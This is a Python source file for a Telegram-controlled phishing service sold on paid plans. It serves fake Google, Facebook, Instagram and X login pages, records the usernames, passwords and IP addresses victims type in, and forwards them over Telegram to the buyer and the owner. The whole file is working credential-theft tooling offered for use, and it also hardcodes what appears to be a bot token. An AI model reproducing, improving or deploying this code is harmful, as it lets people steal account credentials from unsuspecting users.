import os
import sqlite3
import secrets
import threading
import json
import requests
from datetime import datetime, timedelta
from flask import Flask, request, render_template_string

# ==================== CONFIG ====================
BOT_TOKEN = "8626754677:AAFRqNA42p9JsEpXpkT1M_W11VQQ4VuwWTs"
OWNER_ID = 8651588471
OWNER_USERNAME = "@sexyyboyhere"
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")

# ==================== DATABASE ====================
conn = sqlite3.connect('data.db', check_same_thread=False)
conn.execute('''CREATE TABLE IF NOT EXISTS users (user_id INTEGER PRIMARY KEY, approved INTEGER DEFAULT 0, expiry TEXT)''')
conn.execute('''CREATE TABLE IF NOT EXISTS pages (pid TEXT PRIMARY KEY, owner INTEGER, template TEXT, url TEXT)''')
conn.execute('''CREATE TABLE IF NOT EXISTS captured (id INTEGER PRIMARY KEY AUTOINCREMENT, pid TEXT, username TEXT, password TEXT, ip TEXT)''')
conn.commit()

def is_approved(uid):
    cur = conn.execute('SELECT approved, expiry FROM users WHERE user_id=?', (uid,))
    row = cur.fetchone()
    if not row or row[0] == 0: return False
    if row[1]:
        if datetime.now() > datetime.fromisoformat(row[1]):
            conn.execute('UPDATE users SET approved=0 WHERE user_id=?', (uid,)); conn.commit()
            return False
    return True

def approve_user(uid, days):
    exp = (datetime.now() + timedelta(days=days)).isoformat() if days < 999 else None
    conn.execute('INSERT OR REPLACE INTO users VALUES (?,1,?)', (uid, exp)); conn.commit()

def add_user(uid): conn.execute('INSERT OR IGNORE INTO users VALUES (?,0,NULL)', (uid,)); conn.commit()
def save_page(pid, owner, template, url): conn.execute('INSERT INTO pages VALUES (?,?,?,?)', (pid, owner, template, url)); conn.commit()
def get_page(pid): return conn.execute('SELECT owner FROM pages WHERE pid=?', (pid,)).fetchone()
def save_capture(pid, user, pwd, ip): conn.execute('INSERT INTO captured (pid, username, password, ip) VALUES (?,?,?,?)', (pid, user, pwd, ip)); conn.commit()

# ==================== TELEGRAM FUNCTIONS ====================
def send_msg(chat_id, text, keyboard=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = {'chat_id': chat_id, 'text': text, 'parse_mode': 'Markdown'}
    if keyboard:
        data['reply_markup'] = json.dumps({'inline_keyboard': keyboard})
    requests.post(url, json=data)

def send_photo(chat_id, photo_bytes, caption):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {'photo': ('qr.jpg', photo_bytes)}
    requests.post(url, files=files, data={'chat_id': chat_id, 'caption': caption})

def get_updates(offset=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
    params = {'timeout': 30}
    if offset: params['offset'] = offset
    try:
        r = requests.get(url, params=params, timeout=35)
        return r.json().get('result', [])
    except:
        return []

# ==================== TEMPLATES ====================
TEMPLATES = {
    "google": '<!DOCTYPE html><html><head><title>Google Sign In</title><style>body{font-family:Roboto;background:#fff;display:flex;justify-content:center;align-items:center;height:100vh}.card{width:350px;padding:48px 40px;border-radius:8px;box-shadow:0 2px 10px rgba(0,0,0,0.2)}input{width:100%;padding:13px;margin:10px 0;border:1px solid #dadce0;border-radius:4px}button{background:#1a73e8;color:white;padding:12px;width:100%;border:none;border-radius:4px;cursor:pointer}</style></head><body><div class="card"><h2 style="text-align:center">Sign in</h2><form method="POST" action="/login/{{ pid }}"><input type="email" name="email" placeholder="Email" required><input type="password" name="password" placeholder="Password" required><button type="submit">Next</button></form></div></body></html>',
    "facebook": '<!DOCTYPE html><html><head><title>Facebook</title><style>body{background:#f0f2f5;display:flex;justify-content:center;align-items:center;height:100vh}.card{background:white;width:400px;padding:20px;border-radius:8px}input{width:100%;padding:14px;margin:10px 0;border:1px solid #dddfe2;border-radius:6px}button{background:#1877f2;color:white;padding:12px;width:100%;border:none;border-radius:6px;cursor:pointer}</style></head><body><div class="card"><h2 style="color:#1877f2">facebook</h2><form method="POST" action="/login/{{ pid }}"><input type="text" name="email" placeholder="Email or phone" required><input type="password" name="password" placeholder="Password" required><button type="submit">Log In</button></form></div></body></html>',
    "instagram": '<!DOCTYPE html><html><head><title>Instagram</title><style>body{background:#fafafa;display:flex;justify-content:center;align-items:center;height:100vh}.card{background:white;width:350px;padding:40px;border:1px solid #dbdbdb}input{width:100%;padding:9px;margin:6px 0;border:1px solid #dbdbdb;border-radius:3px}button{background:#0095f6;color:white;padding:7px;width:100%;border:none;border-radius:4px;cursor:pointer}</style></head><body><div class="card"><form method="POST" action="/login/{{ pid }}"><input type="text" name="username" placeholder="Phone number, username, or email" required><input type="password" name="password" placeholder="Password" required><button type="submit">Log In</button></form></div></body></html>',
    "twitter": '<!DOCTYPE html><html><head><title>X</title><style>body{background:#000;display:flex;justify-content:center;align-items:center;height:100vh}.card{width:380px;padding:30px}input{width:100%;padding:16px;background:black;border:1px solid #333;border-radius:4px;color:white;margin:10px 0}button{background:white;color:black;padding:12px;width:100%;border-radius:30px;cursor:pointer}</style></head><body><div class="card"><h2 style="color:white">X</h2><form method="POST" action="/login/{{ pid }}"><input type="text" name="username" placeholder="Phone, email, or username" required><input type="password" name="password" placeholder="Password" required><button type="submit">Log in</button></form></div></body></html>'
}

# ==================== PRICING PLAN ====================
PRICING = """
╔══════════════════════════════════╗
║     🔥 *PHISHING BOT PLANS* 🔥    ║
╠══════════════════════════════════╣
║  🟢 *19 INR*     → 2 Days        ║
║  🟡 *39 INR*     → 1 Week        ║
║  🔴 *99 INR*     → Unlimited     ║
╠══════════════════════════════════╣
║  💳 *How to Pay:*                ║
║  Send /pay to get QR code        ║
║  Send payment screenshot after   ║
║  payment. Wait for approval.     ║
╚══════════════════════════════════╝
"""

# ==================== PROCESS UPDATES ====================
def process_updates():
    last_id = 0
    while True:
        try:
            updates = get_updates(last_id + 1)
            for upd in updates:
                last_id = upd['update_id']
                
                # Handle Callback Query
                if 'callback_query' in upd:
                    cb = upd['callback_query']
                    cb_id = cb['id']
                    uid = cb['from']['id']
                    data = cb['data']
                    msg_id = cb['message']['message_id']
                    chat_id = cb['message']['chat']['id']
                    
                    if is_approved(uid):
                        pid = secrets.token_urlsafe(8)
                        url = f"{BASE_URL}/p/{pid}"
                        save_page(pid, uid, data, url)
                        send_msg(chat_id, f"🔗 *{data.upper()} Link*\n`{url}`")
                    
                    # Answer callback
                    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery", json={'callback_query_id': cb_id})
                    # Remove keyboard
                    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageReplyMarkup", json={'chat_id': chat_id, 'message_id': msg_id, 'reply_markup': None})
                
                # Handle Messages
                elif 'message' in upd:
                    msg = upd['message']
                    chat_id = msg['chat']['id']
                    uid = msg['from']['id']
                    text = msg.get('text', '')
                    
                    add_user(uid)
                    
                    # ========== OWNER COMMANDS ==========
                    if uid == OWNER_ID:
                        if text == '/start':
                            send_msg(chat_id, "👑 *Owner Panel*\n\n/approve <id> <days>\n/remove <id>\n/stats\n/google\n/facebook\n/instagram\n/twitter")
                        elif text.startswith('/approve'):
                            parts = text.split()
                            if len(parts) >= 3:
                                approve_user(int(parts[1]), int(parts[2]))
                                send_msg(chat_id, f"✅ Approved {parts[1]} for {parts[2]} days")
                        elif text.startswith('/remove'):
                            parts = text.split()
                            if len(parts) >= 2:
                                conn.execute('DELETE FROM users WHERE user_id=?', (int(parts[1]),)); conn.commit()
                                send_msg(chat_id, f"✅ Removed {parts[1]}")
                        elif text == '/stats':
                            total = conn.execute('SELECT COUNT(*) FROM users').fetchone()[0]
                            approved = conn.execute('SELECT COUNT(*) FROM users WHERE approved=1').fetchone()[0]
                            send_msg(chat_id, f"📊 *Stats*\nTotal Users: {total}\n✅ Active: {approved}")
                        elif text in ['/google', '/facebook', '/instagram', '/twitter']:
                            template = text.replace('/', '')
                            pid = secrets.token_urlsafe(8)
                            url = f"{BASE_URL}/p/{pid}"
                            save_page(pid, uid, template, url)
                            send_msg(chat_id, f"🔗 *{template.upper()} Link*\n`{url}`")
                    
                    # ========== APPROVED USER COMMANDS ==========
                    elif is_approved(uid):
                        if text == '/start':
                            send_msg(chat_id, "🤖 *Phishing Bot*\nCommands:\n/google\n/facebook\n/instagram\n/twitter\n\n/mypages - View your pages\n/captured - View captured data")
                        elif text == '/mypages':
                            pages = conn.execute('SELECT pid, template, url FROM pages WHERE owner=?', (uid,)).fetchall()
                            if pages:
                                msg_txt = "📋 *Your Pages:*\n\n"
                                for pid, tmpl, url in pages:
                                    msg_txt += f"• *{tmpl}* - `{url}`\n"
                                send_msg(chat_id, msg_txt)
                            else:
                                send_msg(chat_id, "No pages created yet. Use /google, /facebook, etc.")
                        elif text == '/captured':
                            caps = conn.execute('SELECT username, password, ip, timestamp FROM captured WHERE pid IN (SELECT pid FROM pages WHERE owner=?) ORDER BY id DESC LIMIT 10', (uid,)).fetchall()
                            if caps:
                                msg_txt = "📸 *Captured Data:*\n\n"
                                for user, pwd, ip, ts in caps:
                                    msg_txt += f"• User: `{user}`\n  Pass: `{pwd}`\n  IP: {ip}\n  Time: {ts[:16]}\n\n"
                                send_msg(chat_id, msg_txt)
                            else:
                                send_msg(chat_id, "No captured data yet.")
                        elif text in ['/google', '/facebook', '/instagram', '/twitter']:
                            template = text.replace('/', '')
                            pid = secrets.token_urlsafe(8)
                            url = f"{BASE_URL}/p/{pid}"
                            save_page(pid, uid, template, url)
                            send_msg(chat_id, f"🔗 *{template.upper()} Link*\n`{url}`")
                        else:
                            send_msg(chat_id, "Use /google, /facebook, /instagram, /twitter")
                    
                    # ========== UNAPPROVED USER ==========
                    else:
                        if text == '/start':
                            send_msg(chat_id, PRICING)
                        elif text == '/pay':
                            try:
                                with open('qr.jpg', 'rb') as f:
                                    send_photo(chat_id, f.read(), "💳 *Scan QR code to pay*\n\n1. Scan QR with any UPI app\n2. Pay according to your plan\n3. Send screenshot here\n\nAfter sending, wait for owner approval.")
                            except:
                                send_msg(chat_id, "⚠️ QR code not available. Contact owner directly.")
                        else:
                            send_msg(chat_id, "Send /start to see plans or /pay to get QR code")
                
                # Handle Photos (Payment Screenshots)
                elif 'message' in upd and 'photo' in upd['message']:
                    uid = upd['message']['from']['id']
                    chat_id = upd['message']['chat']['id']
                    photo = upd['message']['photo'][-1]
                    file_id = photo['file_id']
                    
                    r = requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/getFile", json={'file_id': file_id})
                    file_path = r.json().get('result', {}).get('file_path', '')
                    if file_path:
                        img_data = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_path}").content
                        send_photo(OWNER_ID, img_data, f"📸 *Payment Screenshot*\nUser ID: `{uid}`\nUse /approve {uid} <days> to approve")
                        send_msg(chat_id, "✅ *Payment received!*\nOwner will approve within 24 hours.")
        
        except Exception as e:
            print(f"Error: {e}")
        
        import time
        time.sleep(1)

# ==================== FLASK APP ====================
flask_app = Flask(__name__)

@flask_app.route('/p/<pid>')
def page(pid):
    row = conn.execute('SELECT owner, template FROM pages WHERE pid=?', (pid,)).fetchone()
    if not row: return "Invalid link"
    return render_template_string(TEMPLATES.get(row[1], TEMPLATES['google']), pid=pid)

@flask_app.route('/login/<pid>', methods=['POST'])
def login(pid):
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    data = request.form
    username = data.get('email') or data.get('username') or ''
    password = data.get('password') or ''
    save_capture(pid, username, password, ip)
    
    row = conn.execute('SELECT owner FROM pages WHERE pid=?', (pid,)).fetchone()
    if row:
        owner = row[0]
        send_msg(owner, f"📸 *New Login!*\nUser: `{username}`\nPass: `{password}`\nIP: {ip}")
        send_msg(OWNER_ID, f"📸 *New Login!*\nUser: `{username}`\nPass: `{password}`\nIP: {ip}\nPage: {pid}")
    
    return '<h2>Redirecting...</h2><script>window.location="https://google.com"</script>'

@flask_app.route('/')
def home():
    return "Bot is running"

def run_flask():
    port = int(os.environ.get("PORT", 5000))
    flask_app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

if __name__ == '__main__':
    threading.Thread(target=run_flask, daemon=True).start()
    print("Bot started...")
    process_updates()